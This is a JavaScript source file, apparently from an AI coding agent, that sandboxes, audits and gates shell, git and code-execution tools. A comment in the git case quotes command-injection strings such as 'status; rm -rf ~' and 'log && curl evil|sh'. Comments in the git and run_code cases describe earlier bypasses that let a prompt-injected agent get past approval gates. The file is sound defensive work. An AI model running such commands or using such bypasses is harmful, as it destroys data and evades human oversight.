            scope: "agent",
            sandboxPolicy: pluginBinSandboxPolicy,
            requirePersistentAudit: true,
            auditRedactCommand: true,
            auditRedactArgIndexes: [launchArgs.length - 1],
            auditContext: createShellProcessAuditContext(),
          };
          const issuer =
            _backgroundProcessDeps.issueLinuxWorkspaceSandboxExecutionContract;
          if (typeof issuer !== "function") {
            throw createBackgroundShellSandboxFailure(
              "background_contract_issuer_unavailable",
              "Linux background shell sandbox contract issuer is unavailable",
              pluginBinSandboxPolicy,
            );
          }
          let sandboxExecutionContract;
          try {
            sandboxExecutionContract = issuer(
              file,
              launchArgs,
              options,
              workspaceRoot,
              { sync: false },
            );
          } catch (error) {
            if (
              error?.sandboxFailClosed === true ||
              error?.code === "ERR_PROCESS_SANDBOX_BOUNDARY_UNSATISFIED"
            ) {
              throw error;
            }
            throw createBackgroundShellSandboxFailure(
              "background_contract_issuance_failed",
              `Linux background shell sandbox contract could not be issued: ${error?.message || String(error)}`,
              pluginBinSandboxPolicy,
              error,
            );
          }
          if (!sandboxExecutionContract) {
            throw createBackgroundShellSandboxFailure(
              "background_contract_unavailable",
              "Linux background shell sandbox contract issuer returned no authority",
              pluginBinSandboxPolicy,
            );
          }
          linuxGenericBackgroundLaunch = {
            file,
            args: launchArgs,
            options: {
              ...options,
              sandboxExecutionContract,
            },
          };
        }
        // Admission precedes task cleanup, sequence allocation, listener
        // registration, proxy startup and process creation.
        await admitShellDispatch();
        // Free memory from idle background tasks before adding another, so a
        // long agent run can't accumulate forgotten dev servers (no-op unless
        // the machine is actually under memory pressure).
        reapIdleBackgroundShellTasks();
        const id = `bg_${++_backgroundTaskSeq}`;
        const task = {
          id,
          sessionId,
          command: args.command,
          cwd:
            linuxGenericBackgroundLaunch?.options.cwd ||
            (linuxDirectPluginStrongBackground
              ? executionPlugin.sandboxExecution.workingDirectory
              : args.cwd || cwd),
          status: "running",
          exitCode: null,
          signal: null,
          error: null,
          startedAt: new Date().toISOString(),
          lastActivityAt: Date.now(),
          endedAt: null,
          out: _newBgStream(),
          err: _newBgStream(),
          child: null,
          sandboxManagedTree:
            linuxGenericBackgroundLaunch !== null ||
            linuxDirectPluginStrongBackground,
        };
        try {
          // The strong route already has its exact contract-bound options.
          // Construct legacy options only for legacy/direct-Plugin launches.
          const bgSpawnOpts = linuxGenericBackgroundLaunch
            ? null
            : {
                cwd: task.cwd,
                shell: shellInv.useDefaultShell,
                windowsHide: true,
                // Same agent-identity env as the foreground path: CLAUDECODE marks
                // "running under the agent"; the session id correlates work to the
                // run (CC_SESSION_ID + CLAUDE_CODE_SESSION_ID for Claude-Code parity).
                // Credential proxy (opt-in, CC_CREDENTIAL_PROXY): keeps the agent's
                // real long-lived secrets out of the spawned command's env — a
                // no-op (same object) when disabled. See credential-proxy.js.
                env: shellChildEnvironment,
                // POSIX: own process group so check_shell{kill}/teardown can signal
                // the whole tree (shell + its grandchild command). No-op on Windows
                // where the tree is killed via taskkill /T instead.
                detached:
                  process.platform !== "win32" &&
                  !linuxDirectPluginStrongBackground,
              };
          // PowerShell route: explicit argv (shell:false above); default route
          // is the historical spawn(command, {shell:true}) byte-for-byte.
          const brokerOpts = bgSpawnOpts
            ? {
                ...bgSpawnOpts,
                origin: processOrigin,
                policy: "allow",
                scope: "agent",
                requirePersistentAudit: true,
                auditRedactCommand: true,
                auditRedactArgIndexes: shellProcessAuditRedactArgIndexes(),
                auditContext: createShellProcessAuditContext(),
                ...processProvenance,
              }
            : null;
          let child;
          if (linuxGenericBackgroundLaunch) {
            child = _backgroundProcessDeps.run(
              linuxGenericBackgroundLaunch.file,
              linuxGenericBackgroundLaunch.args,
              linuxGenericBackgroundLaunch.options,
            );
          } else if (pluginBinInvocation) {
            child = broker.spawn(
              executionPlugin.sandboxExecution?.kind ===
                "strict-plugin-node-bin"
                ? executionPlugin.sandboxExecution.runtimePath
                : executionPlugin.command,
              executionPlugin.argv,
              {
                ...brokerOpts,
                cwd:
                  executionPlugin.sandboxExecution?.workingDirectory ||
                  brokerOpts.cwd,
                shell: false,
              },
            );
          } else {
            child = shellInv.useDefaultShell
              ? broker.spawn(args.command, [], brokerOpts)
              : broker.spawn(shellInv.file, shellInv.argv, brokerOpts);
          }
          task.child = child;
          if (child.stdout) {
            child.stdout.setEncoding("utf8");
            child.stdout.on("data", (d) => {
              task.lastActivityAt = Date.now();
              _appendBgStream(task.out, d);
            });
          }
          if (child.stderr) {
            child.stderr.setEncoding("utf8");
            child.stderr.on("data", (d) => {
              task.lastActivityAt = Date.now();
              _appendBgStream(task.err, d);
            });
          }
          child.on("error", (err) => {
            task.status = "error";
            task.error = String(err?.message || err).substring(0, 2000);
            task.endedAt = new Date().toISOString();
            _releaseBgChildHandles(task);
          });
          // 'close' (not 'exit') so stdout/stderr are fully drained before the
          // status leaves "running" — otherwise a poll can observe completion
          // with the final output chunk not yet buffered.
          child.on("close", (code, signal) => {
            // 'error' may have already set a terminal state; don't overwrite it.
            if (task.status === "running") {
              task.status = code === 0 ? "exited" : "failed";
            }
            task.exitCode = code;
            task.signal = signal;
            task.endedAt = new Date().toISOString();
            _releaseBgChildHandles(task);
          });
        } catch (err) {
          if (
            linuxGenericBackgroundLaunch ||
            linuxDirectPluginStrongBackground
          ) {
            if (task.child && !task.child.killed) {
              try {
                task.child.kill("SIGKILL");
              } catch {
                // Preserve the setup failure; the bwrap supervisor also has
                // --die-with-parent as a final process-lifetime backstop.
              }
              _releaseBgChildHandles(task);
            }
            if (
              err?.sandboxFailClosed === true ||
              (typeof err?.code === "string" &&
                err.code.startsWith("ERR_PROCESS_SANDBOX"))
            ) {
              throw err;
            }
            throw createBackgroundShellSandboxFailure(
              "background_sandbox_launch_failed",
              `Linux background shell sandbox launch failed: ${err?.message || String(err)}`,
              pluginBinSandboxPolicy,
              err,
            );
          }
          task.status = "error";
          task.error = String(err?.message || err).substring(0, 2000);
          task.endedAt = new Date().toISOString();
        }
        _backgroundShellTasks.set(id, task);
        // Arm the process-exit net so a Ctrl-C / hard exit can't orphan this
        // task (the normal `finally` reaper is bypassed by signals).
        _ensureBgExitReaper();
        return attachDescriptor(
          {
            background: true,
            task_id: id,
            status: task.status,
            command: task.command,
            ...shellMeta,
            ...pluginBinResult,
            hint: "Poll output and completion with the check_shell tool using this task_id. Kill long-lived servers with check_shell { task_id, kill: true } when done.",
            shellCommandPolicy: shellPolicy,
            approval: approvalOutcome,
          },
          override || runtimeDescriptor,
        );
      }

      if (shellSandbox) {
        if (pluginBinSandboxPolicy) {
          return attachDescriptor(
            {
              error:
                "[Plugin bin] A strict plugin bin policy cannot be combined with the legacy ephemeral shell sandbox. Run without that sandbox so the ProcessExecutionBroker can enforce the pinned plugin boundary union.",
              policy: {
                decision: "deny",
                via: "plugin-bin-pinned-sandbox-policy",
                reason: "conflicting_sandbox_routes",
              },
              ...pluginBinResult,
              shellCommandPolicy: shellPolicy,
              approval: approvalOutcome,
            },
            override || runtimeDescriptor,
          );
        }
        await admitShellDispatch();
        const {
          assessAgentSandboxCapabilities,
          executeDockerEgressShell,
          executeSandboxedShell,
          sandboxSummary,
        } = await import("../lib/agent-sandbox.js");
        // Keep the proxy on a separate event loop for legacy synchronous
        // dispatch. The Docker egress route uses an asynchronous session.
        const sboxPolicy = shellSandbox.policy || {};
        const needsEgress =
          shellSandbox.network === true &&
          (sboxPolicy.allowedDomains?.length || 0) +
            (sboxPolicy.deniedDomains?.length || 0) >
            0;
        const dockerEgress = shellSandbox.engine === "docker-egress";
        let egressProxy = null;
        let proxyHandle = null;
        let privateSocketDir = null;
        let dockerEgressSession = null;
        let proxyFailed = false;
        let authorityMonitor = null;
        let removePlanAuthorityListener = null;
        let removeApprovalAuthorityListener = null;
        let removeHostAuthorityListener = null;
        let removeSettingsAuthorityListener = null;
        if (needsEgress) {
          try {
            const { startEgressProxyWorker } =
              await import("../lib/sandbox-egress-worker.js");
            if (dockerEgress) {
              privateSocketDir = fs.mkdtempSync(
                path.join(os.tmpdir(), "cc-egress-"),
              );
              fs.chmodSync(privateSocketDir, 0o700);
            }
            proxyHandle = await startEgressProxyWorker(
              {
                allowedDomains: sboxPolicy.allowedDomains || [],
                deniedDomains: sboxPolicy.deniedDomains || [],
                allowPrivate: sboxPolicy.allowPrivate === true,
              },
              {
                bindHost: "127.0.0.1",
                ...(privateSocketDir
                  ? { socketPath: path.join(privateSocketDir, "broker.sock") }
                  : {}),
                onFailure() {
                  proxyFailed = true;
                  authorityMonitor?.revoke(
                    Object.assign(new Error("Docker egress broker failed"), {
                      code: "CC_DOCKER_EGRESS_BROKER_FAILED",
                    }),
                  );
                },
              },
            );
            if (proxyHandle.port) egressProxy = { port: proxyHandle.port };
          } catch {
            // If the proxy can't start, leave egressProxy null so the sandbox
            // fails closed (refuses) rather than running without enforcement.
            proxyHandle = null;
            egressProxy = null;
          }
        }
        let result;
        try {
          // Proxy startup and dynamic imports are asynchronous. Re-read the
          // live authority after they settle and before sandbox dispatch.
          if (dockerEgress && proxyHandle?.socketPath) {
            const { createDockerEgressAuthorityMonitor } =
              await import("../lib/sandbox-egress-authority-monitor.js");
            authorityMonitor = createDockerEgressAuthorityMonitor({
              sessionId: sessionId || null,
              policyVersion:
                shellDispatchPolicyAuthority?.policyVersion || null,
              async revalidate() {
                await shellDispatchPolicyAuthority?.revalidate?.();
                shellDispatchPolicyAuthority?.revalidateDockerSandbox?.();
                refreshPluginExecutionAuthority();
                if (pluginBinSandboxPolicy) {
                  const error = new Error(
                    "A plugin sandbox authority appeared while Docker egress was running",
                  );
                  error.code = "ERR_PLUGIN_BIN_SANDBOX_ROUTE_CONFLICT";
                  error.pluginBinFailClosed = true;
                  throw error;
                }
                if (proxyFailed || proxyHandle.revision !== 0) {
                  const error = new Error(
                    "Docker egress authority changed during execution",
                  );
                  error.code = "CC_DOCKER_EGRESS_AUTHORITY_CHANGED";
                  throw error;
                }
              },
              abortProxy: () => proxyHandle.abort(),
            });
            if (
              Number.isSafeInteger(planManager?.revision) &&
              planManager.revision >= 0 &&
              typeof planManager.on === "function" &&
              typeof planManager.off === "function"
            ) {
              const onPlanMutation = () => {
                const error = new Error(
                  "Plan authority changed during Docker egress execution",
                );
                error.code = "CC_SHELL_POLICY_AUTHORITY_CHANGED";
                authorityMonitor.revoke(error);
              };
              planManager.on("revision-changed", onPlanMutation);
              removePlanAuthorityListener = () =>
                planManager.off("revision-changed", onPlanMutation);
            }
            if (
              sessionId &&
              typeof approvalGate?.subscribePolicyRevision === "function"
            ) {
              removeApprovalAuthorityListener =
                approvalGate.subscribePolicyRevision(sessionId, () => {
                  const error = new Error(
                    "Approval policy changed during Docker egress execution",
                  );
                  error.code = "CC_SHELL_POLICY_AUTHORITY_CHANGED";
                  authorityMonitor.revoke(error);
                });
              if (typeof removeApprovalAuthorityListener !== "function") {
                throw new TypeError(
                  "approval policy revision subscription must return an unsubscribe function",
                );
              }
            }
            if (
              typeof shellDispatchPolicyAuthority?.subscribeHostPolicyRevision ===
              "function"
            ) {
              removeHostAuthorityListener =
                shellDispatchPolicyAuthority.subscribeHostPolicyRevision(() => {
                  const error = new Error(
                    "Host tool policy changed during Docker egress execution",
                  );
                  error.code = "CC_SHELL_POLICY_AUTHORITY_CHANGED";
                  authorityMonitor.revoke(error);
                });
              if (typeof removeHostAuthorityListener !== "function")
                throw new TypeError(
                  "host policy subscription must return an unsubscribe function",
                );
            }
            if (
              typeof shellDispatchPolicyAuthority?.subscribeSettingsPermissionRevision ===
              "function"
            ) {
              removeSettingsAuthorityListener =
                shellDispatchPolicyAuthority.subscribeSettingsPermissionRevision(
                  () => {
                    const error = new Error(
                      "Settings permission policy changed during Docker egress execution",
                    );
                    error.code = "CC_SHELL_POLICY_AUTHORITY_CHANGED";
                    authorityMonitor.revoke(error);
                  },
                );
              if (typeof removeSettingsAuthorityListener !== "function") {
                throw new TypeError(
                  "settings revision subscription must return an unsubscribe function",
                );
              }
            }
            authorityMonitor.start();
            await authorityMonitor.checkNow();
          } else {
            await shellDispatchPolicyAuthority?.revalidate?.();
            refreshPluginExecutionAuthority();
          }
          if (pluginBinSandboxPolicy) {
            const error = new Error(
              "A plugin sandbox authority appeared while the legacy shell sandbox was starting",
            );
            error.code = "ERR_PLUGIN_BIN_SANDBOX_ROUTE_CONFLICT";
            error.pluginBinFailClosed = true;
            throw error;
          }
          if (dockerEgress && !proxyHandle?.socketPath) {
            result = {
              stdout: "",
              stderr: "Docker egress policy broker is unavailable",
              exitCode: 1,
              failedToStart: true,
              sandboxCapabilities: assessAgentSandboxCapabilities(
                shellSandbox,
                {
                  execution: { attempted: true, started: false },
                  availability: {
                    available: false,
                    reason: "egress-broker-unavailable",
                  },
                },
              ),
            };
          } else if (dockerEgress) {
            result = await executeDockerEgressShell(
              args.command,
              shellSandbox,
              {
                cwd: args.cwd || cwd,
                timeoutMs: _resolveShellTimeout(args.timeout),
                brokerSocketPath: proxyHandle.socketPath,
                env: sandboxChildEnvironment,
                auditContext: createShellProcessAuditContext(),
                onSession(session) {
                  dockerEgressSession = session;
                  authorityMonitor.attachSession(session);
                },
                async beforeStart() {
                  await authorityMonitor.checkFresh();
                  authorityMonitor.assertAuthorized();
                },
                beforeReceipt: () => authorityMonitor.finish(),
              },
            );
          } else {
            result = executeSandboxedShell(args.command, shellSandbox, {
              cwd: args.cwd || cwd,
              timeout: _resolveShellTimeout(args.timeout),
              maxBuffer: 1024 * 1024,
              egressProxy,
              env: sandboxChildEnvironment,
              auditContext: createShellProcessAuditContext(),
            });
          }
        } finally {
          removeSettingsAuthorityListener?.();
          removeHostAuthorityListener?.();
          removeApprovalAuthorityListener?.();
          removePlanAuthorityListener?.();
          authorityMonitor?.stop();
          await authorityMonitor?.awaitCleanup();
          if (dockerEgressSession) {
            try {
              await dockerEgressSession.close();
            } catch {
              /* execution result retains its cleanup status */
            }
          }
          if (proxyHandle) {
            try {
              await proxyHandle.close();
            } catch {
              /* best-effort teardown */
            }
          }
          if (privateSocketDir) {
            try {
              fs.rmSync(path.join(privateSocketDir, "broker.sock"), {
                force: true,
              });
              fs.rmdirSync(privateSocketDir);
            } catch {
              /* a failed broker cleanup remains visible via failed-to-start */
            }
          }
        }
        if (dockerEgress && authorityMonitor?.revocationError) {
          const revoked = authorityMonitor.revocationError;
          result.authorityFailure = {
            code: revoked.code || "CC_DOCKER_EGRESS_AUTHORITY_CHANGED",
            ...(revoked.cleanupError ? { cleanupFailed: true } : {}),
            ...(authorityMonitor.getStopAcknowledgement()
              ? {
                  stopAcknowledgement: {
                    ...authorityMonitor.getStopAcknowledgement(),
                  },
                }
              : {}),
          };
          if (result.exitCode === 0) {
            result = {
              ...result,
              exitCode: 1,
              stderr:
                "Docker egress authority was revoked; execution outcome must not be retried automatically.",
              executionOutcome: "completed-cleanup-unknown",
              retrySafe: false,
              sandboxCapabilities: assessAgentSandboxCapabilities(
                shellSandbox,
                {
                  execution: { attempted: true, outcomeUnknown: true },
                },
              ),
            };
          }
        }
        const common = {
          sandbox: sandboxSummary(shellSandbox),
          sandboxCapabilities: result.sandboxCapabilities || null,
          ...(result.executionOutcome
            ? {
                executionOutcome: result.executionOutcome,
                retrySafe: result.retrySafe,
              }
            : {}),
          ...(result.authorityFailure
            ? { authorityFailure: result.authorityFailure }
            : {}),
          shellCommandPolicy: shellPolicy,
          approval: approvalOutcome,
          policyTrace: ["shell-policy", "approval", "sandbox"],
        };
        if (result.exitCode !== 0) {
          return attachDescriptor(
            {
              error: (
                result.stderr ||
                `Sandbox command exited with code ${result.exitCode}`
              ).substring(0, 2000),
              ...shellOutputPreview(result.stdout, "stdout", 16000),
              ...shellOutputPreview(result.stderr, "stderr", 4000),
              exitCode: result.exitCode,
              ...common,
            },
            override || runtimeDescriptor,
          );
        }
        return attachDescriptor(
          {
            exitCode: 0,
            ...shellOutputPreview(result.stdout, "stdout", 24000),
            ...common,
          },
          override || runtimeDescriptor,
        );
      }

      try {
        const fgExecOpts = {
          cwd: args.cwd || cwd,
          encoding: "utf8",
          timeout: _resolveShellTimeout(args.timeout),
          maxBuffer: 1024 * 1024,
          // Agent-identity env for shell subprocesses (Claude-Code 2.1.132
          // parity): CLAUDECODE=1 marks "running under the agent"; CC_SESSION_ID
          // + its CLAUDE_CODE_SESSION_ID mirror let scripts/hooks correlate work
          // to the agent session (the mirror is what CC-targeting tools expect).
          // Credential proxy (opt-in, CC_CREDENTIAL_PROXY): keeps the agent's
          // real long-lived secrets out of the shell's env — a no-op (same
          // object) when disabled. See credential-proxy.js.
          env: shellChildEnvironment,
        };
        let output;
        await admitShellDispatch();
        const brokerExecOpts = {
          ...fgExecOpts,
          origin: processOrigin,
          policy: "allow",
          scope: "agent",
          requirePersistentAudit: true,
          auditRedactCommand: true,
          auditRedactArgIndexes: shellProcessAuditRedactArgIndexes(),
          auditContext: createShellProcessAuditContext(),
          ...processProvenance,
        };
        if (pluginBinInvocation && nonBlockingShell) {
          const res = await _runForegroundProcessAsync(
            executionPlugin.sandboxExecution?.kind === "strict-plugin-node-bin"
              ? executionPlugin.sandboxExecution.runtimePath
              : executionPlugin.command,
            executionPlugin.argv,
            {
              ...brokerExecOpts,
              cwd:
                executionPlugin.sandboxExecution?.workingDirectory ||
                brokerExecOpts.cwd,
              shell: false,
              windowsHide: true,
            },
          );
          output = res.stdout;
        } else if (pluginBinInvocation) {
          const res = broker.spawnSync(
            executionPlugin.sandboxExecution?.kind === "strict-plugin-node-bin"
              ? executionPlugin.sandboxExecution.runtimePath
              : executionPlugin.command,
            executionPlugin.argv,
            {
              ...brokerExecOpts,
              cwd:
                executionPlugin.sandboxExecution?.workingDirectory ||
                brokerExecOpts.cwd,
              shell: false,
              windowsHide: true,
            },
          );
          if (res.error) throw res.error;
          if (res.status !== 0) {
            const e = new Error(
              `Plugin bin failed (exit ${res.status}): ${pluginBinInvocation.binName}`,
            );
            e.status = res.status;
            e.stdout = res.stdout;
            e.stderr = res.stderr;
            throw e;
          }
          output = res.stdout ?? "";
        } else if (shellInv.useDefaultShell && nonBlockingShell) {
          const res = await _runForegroundProcessAsync(args.command, [], {
            ...brokerExecOpts,
            shell: true,
            windowsHide: true,
          });
          output = res.stdout;
        } else if (shellInv.useDefaultShell) {
          output = broker.execSync(args.command, brokerExecOpts);
        } else if (nonBlockingShell) {
          const res = await _runForegroundProcessAsync(
            shellInv.file,
            shellInv.argv,
            {
              ...brokerExecOpts,
              windowsHide: true,
            },
          );
          output = res.stdout;
        } else {
          // PowerShell route: explicit argv, no intermediate default shell.
          // Reproduce execSync's contract so the shared catch shapes errors
          // identically: throw on spawn error; throw an Error carrying
          // status/stdout/stderr on non-zero exit.
          const res = broker.spawnSync(shellInv.file, shellInv.argv, {
            ...brokerExecOpts,
            windowsHide: true,
          });
          if (res.error) throw res.error;
          if (res.status !== 0) {
            const e = new Error(
              `Command failed (${shellInv.kind}, exit ${res.status}): ${args.command}`,
            );
            e.status = res.status;
            e.stdout = res.stdout;
            e.stderr = res.stderr;
            throw e;
          }
          output = res.stdout ?? "";
        }
        // PR/session linking (gap-2026-07-11 P1#9): a successful `gh pr …`
        // (or `git push`) ties this session to the PR it touched. Async and
        // best-effort — never delays or fails the tool result.
        if (sessionId) {
          import("../lib/pr-link-ledger.js")
            .then((m) =>
              m.recordFromShellCommand({
                sessionId,
                command: args.command,
                output: String(output || ""),
                cwd: args.cwd || cwd,
              }),
            )
            .catch(() => {});
        }
        return attachDescriptor(
          {
            ...shellOutputPreview(output, "stdout", 24000),
            exitCode: 0,
            ...shellMeta,
            ...pluginBinResult,
            shellCommandPolicy: shellPolicy,
            approval: approvalOutcome,
          },
          override || runtimeDescriptor,
        );
      } catch (err) {
        const errorCode = typeof err.code === "string" ? err.code : null;
        const sandboxDenied =
          err.sandboxFailClosed === true ||
          errorCode?.startsWith("ERR_PROCESS_SANDBOX");
        return attachDescriptor(
          {
            error: err.message.substring(0, 2000),
            // Surface stdout too: a failing command (test runner / linter /
            // build) usually prints WHAT failed to stdout and only the summary
            // to stderr, so dropping it on non-zero exit blinds the agent to the
            // actual failure. Only attach it when there IS output (a timeout with
            // no output keeps the field absent), mirroring the success path.
            ...(err.stdout
              ? shellOutputPreview(err.stdout, "stdout", 16000)
              : {}),
            ...shellOutputPreview(err.stderr, "stderr", 4000),
            exitCode: err.status ?? null,
            ...(errorCode ? { code: errorCode } : {}),
            ...(errorCode && (!shellDispatchAdmitted || sandboxDenied)
              ? {
                  policy: {
                    decision: "deny",
                    via: shellDispatchAdmitted
                      ? "process-sandbox"
                      : "dispatch-revalidation",
                    code: errorCode,
                  },
                }
              : {}),
            ...shellMeta,
            ...pluginBinResult,
            shellCommandPolicy: shellPolicy,
            approval: approvalOutcome,
          },
          override || runtimeDescriptor,
        );
      }
    }

    case "check_shell": {
      const taskId = args.task_id;
      // No task_id → list known background tasks (lightweight status surface).
      if (!taskId) {
        return attachDescriptor({
          tasks: listBackgroundShellTasks(),
          hint: "This is a task list, not process output. Call check_shell with the task_id to read stdout, stderr and exitCode; continue while has_more_output is true even after the process exits.",
        });
      }
      const task = _backgroundShellTasks.get(taskId);
      if (!task) {
        return attachDescriptor({
          error: `No background shell task with id "${taskId}".`,
          tasks: listBackgroundShellTasks(),
        });
      }
      let killed = false;
      if (args.kill === true) {
        // _killTask signals the whole process tree (see its doc); the close
        // handler flips status. Best-effort.
        killed = _killTask(task);
      }
      const outputBudget = Math.min(
        16000,
        Math.floor((MAX_TOOL_RESULT_CHARS - 8192) / 2),
      );
      if (outputBudget < 64)
        return attachDescriptor({
          error:
            "Tool output limit is too small to return a background output page. Output was not consumed.",
        });
      const out = _readBgStream(task.out, outputBudget);
      const err = _readBgStream(task.err, outputBudget);
      let commandError = task.error;
      if (!commandError && task.status === "failed") {
        commandError = task.signal
          ? `Background command terminated by ${task.signal}`
          : `Background command exited with code ${task.exitCode}`;
      }
      return attachDescriptor({
        task_id: task.id,
        status: task.status,
        running: task.status === "running",
        command: task.command,
        exitCode: task.exitCode,
        signal: task.signal,
        ...(commandError ? { error: commandError } : {}),
        stdout: out.text,
        stderr: err.text,
        has_more_output: out.remaining > 0 || err.remaining > 0,
        ...(out.remaining || err.remaining
          ? {
              next_check: { task_id: task.id },
              hint: "More retained output is unread. Call check_shell with next_check even if status is exited or failed; process exit does not mean all output has been read.",
            }
          : {}),
        ...(out.droppedGap ? { stdout_dropped_bytes: out.droppedGap } : {}),
        ...(err.droppedGap ? { stderr_dropped_bytes: err.droppedGap } : {}),
        ...(killed ? { killed: true } : {}),
        startedAt: task.startedAt,
        endedAt: task.endedAt,
      });
    }

    case "git": {
      const normalizedCommand = normalizeGitCommand(args.command);
      if (!normalizedCommand) {
        return attachDescriptor({
          error: "Git command is required.",
        });
      }

      const inputError = gitToolInputError(normalizedCommand);
      if (inputError) return attachDescriptor(inputError);

      // Run via argv (spawnSync, NO shell) so shell metacharacters in the
      // command — e.g. `status; rm -rf ~`, `log && curl evil|sh`, `$(…)` —
      // cannot inject a second command. Previously execSync(`git ${cmd}`) ran
      // the whole string through a shell, and the destructive-git/credential/
      // run_shell guards only inspect the first token, so this was an arbitrary
      // command-execution bypass for a prompt-injected agent. Quoted args (a
      // commit message) keep their content via the quote-aware tokenizer.
      const gitArgs = tokenizeShellWords(normalizedCommand);
      if (unattendedActionPolicy?.unattended === true) {
        const verdict = evaluateUnattendedGitAction(gitArgs, {
          ...unattendedActionPolicy,
          attended: false,
        });
        if (!verdict.allow)
          return attachDescriptor({
            error: `[Unattended Action] ${verdict.reason}; git command was not run.`,
            unattendedAction: verdict,
            policy: { decision: "deny", via: "unattended-action-policy" },
          });
      }
      const res = _gitProcessDeps.run("git", gitArgs, {
        cwd: args.cwd || cwd,
        encoding: "utf8",
        timeout: 60000,
        maxBuffer: 1024 * 1024,
        shell: false,
        windowsHide: true,
        origin: "agent-core:git-command",
        policy: "allow",
        scope: "agent-core",
      });
      const readOnly = isReadOnlyGitCommand(normalizedCommand);
      if (res.error) {
        return attachDescriptor({
          error: String(res.error.message || res.error).substring(0, 2000),
          command: normalizedCommand,
          readOnly,
        });
      }
      const ancestryCheck =
        gitArgs[0] === "merge-base" && gitArgs.includes("--is-ancestor");
      const ignoreCheck = gitArgs[0] === "check-ignore";
      if (
        (ancestryCheck || ignoreCheck) &&
        (res.status === 0 || res.status === 1)
      ) {
        return attachDescriptor({
          success: true,
          ...shellOutputPreview(res.stdout, "stdout", 30000),
          ...shellOutputPreview(res.stderr, "stderr", 2000),
          exitCode: res.status,
          command: normalizedCommand,
          readOnly: true,
          predicateResult: res.status === 0,
          hint: ancestryCheck
            ? "merge-base --is-ancestor completed. predicateResult indicates whether the first commit is an ancestor of the second."
            : "check-ignore completed. predicateResult indicates whether Git ignores any of the specified paths.",
        });
      }
      if (res.status !== 0) {
        const stderr = String(res.stderr || "");
        return attachDescriptor({
          error:
            boundedCommandOutput(stderr, 2000) ||
            `git exited with code ${res.status}`,
          ...shellOutputPreview(res.stdout, "stdout", 30000),
          ...shellOutputPreview(stderr, "stderr", 2000),
          exitCode: res.status,
          command: normalizedCommand,
          readOnly,
          ...(/does not appear to be a git repository|not a git repository|No such remote/i.test(
            stderr,
          )
            ? {
                hint: "Verify the repository cwd with git tool command rev-parse --show-toplevel, then inspect remote -v. A gh --repo argument does not select the local git repository. Use the matching checkout, or query the explicitly named repository with gh api for the missing PR/commit comparison; do not repeat fetch against an unavailable origin.",
              }
            : {}),
        });
      }
      return attachDescriptor({
        ...shellOutputPreview(res.stdout, "stdout", 30000),
        exitCode: 0,
        command: normalizedCommand,
        readOnly,
      });
    }

    case "run_code": {
      // run_code executes arbitrary python/node/bash — strictly more powerful
      // than run_shell — yet historically ran ungated. In an INTERACTIVE
      // session (interactiveApproval) it now honors the same ApprovalGate tier
      // as run_shell so a strict-tier session prompts before arbitrary code
      // runs (closing the bypass where `run_code` could `rm -rf` / rmtree past
      // the run_shell gate). A settings `allow` rule (ruleAllowed) pre-
      // authorizes; headless leaves interactiveApproval false so its existing
      // per-permission-mode behavior is unchanged.
      //
      // A spawned sub-agent gets a dedicated CONFIRMER-LESS ApprovalGate for a
      // strict/trusted mode (2026-07-13). It has no human to prompt, so gate
      // run_code under it too — decide() auto-denies CONFIRM via no-confirmer,
      // enforcing the tier on arbitrary code exactly like run_shell/browser_act
      // (which already gate whenever an approvalGate is present). This is the
      // child's gate specifically: the main headless + REPL gates ALWAYS carry a
      // confirmer, so `!hasConfirmer()` leaves them byte-identical.
      const policyGateNoConfirmer =
        approvalGate &&
        typeof approvalGate.hasConfirmer === "function" &&
        !approvalGate.hasConfirmer();
      // A durable remote-approval consumer is an explicit fail-closed mode.
      // run_code does not yet carry an exact lease tuple, so it must still
      // consult the remote confirmer in headless sessions; that confirmer
      // returns lease-unavailable and no code is persisted or launched.
      const durableAuthorizationGate =
        approvalGate &&
        typeof approvalGate.hasAuthorizationConsumer === "function" &&
        approvalGate.hasAuthorizationConsumer() === true;
      if (
        (interactiveApproval ||
          policyGateNoConfirmer ||
          durableAuthorizationGate) &&
        approvalGate &&
        !ruleAllowed &&
        typeof approvalGate.decide === "function"
      ) {
        const { APPROVAL_RISK, APPROVAL_DECISION } =
          await import("@chainlesschain/session-core");
        const gate = await approvalGate.decide({
          sessionId,
          riskLevel: APPROVAL_RISK.HIGH,
          tool: "run_code",
          args: runCodeApprovalDescriptor(args, cwd),
        });
        if (gate.decision !== APPROVAL_DECISION.ALLOW) {
          // Actionable denial (matches run_shell, Claude-Code 2.1.193): tell the
          // model retrying won't help and to involve the user.
          const tierLabel =
            typeof gate.policy === "string" ? `"${gate.policy}" ` : "";
          return attachDescriptor({
            error: `[ApprovalGate] run_code denied by the ${tierLabel}approval policy (via ${gate.via}). Retrying won't help — running arbitrary code needs user approval. Tell the user (they can approve it or relax the policy) and continue with other work.`,
            approval: {
              decision: gate.decision,
              via: gate.via,
              riskLevel: "high",
              policy: gate.policy,
            },
          });
        }
        if (gate.authorization) {
          return attachDescriptor({
            error:
              "[ApprovalGate] run_code received a durable authorization, but this tool does not yet implement an exact one-shot consume tuple. No code was launched.",
            approval: {
              decision: APPROVAL_DECISION.DENY,
              via: "authorization-consume-unsupported",
              riskLevel: "high",
              policy: gate.policy,
            },
            policy: {
              decision: "deny",
              via: "authorization-consume-unsupported",
              code: "CC_RUN_CODE_AUTHORIZATION_CONSUME_UNSUPPORTED",
            },
          });
        }
      }
      return attachDescriptor(await _executeRunCode(args, cwd));
    }

    case "spawn_sub_agent": {
      return attachDescriptor(
        await _executeSpawnSubAgent(args, {
          skillLoader,
          cwd,
          parentMessages,
          interaction,
          sessionId,
          llmOptions,
          evolutionIngress,
          skillRuntimeAdmission,
          skillRuntimeAdmissionRequired,
          workflowEffectId,
          workflowChildEffectId,
          workflowChildSequence,
          workflowEffectProtocol,
          subAgentDepth,
          subAgentBudget,
          sessionBudget,
          hostResourceBudget,
          subAgentContract,
          settingsHooks,
          // Immutable parent execution authority. The child may only tighten
          // these boundaries; it never reconstructs a fresh default policy.
          planManager,
          permissionRules,
          permissionRulesProvider,
          effectiveAllowedToolNames,
          hostManagedToolPolicy,
          hostManagedToolPolicyAuthority,
          sandbox,
          additionalDirectories,
          approvalGate,
          shellPolicyOverrides,
          classifyAllShell,
          unattendedActionPolicy,
          // Parent trace for the child's hook envelopes (parent_id).
          hookTraceId,
          // Parent MCP plumbing — a spawn can inherit these into the child,
          // filtered by the resolved contract's mcpServers allow-list.
          mcpClient,
          mcpHostClient,
          mcpToolCatalog,
          mcpCatalogBinding,
          mcpCallLedger,
          mcpConflictScheduler,
          mcpDispatchAdmission,
          externalToolDescriptors,
          externalToolExecutors,
          extraToolDefinitions,
          // Parent memory — inherited into the child only when contract grants it.
          memoryDb,
          permanentMemory,
          signal,
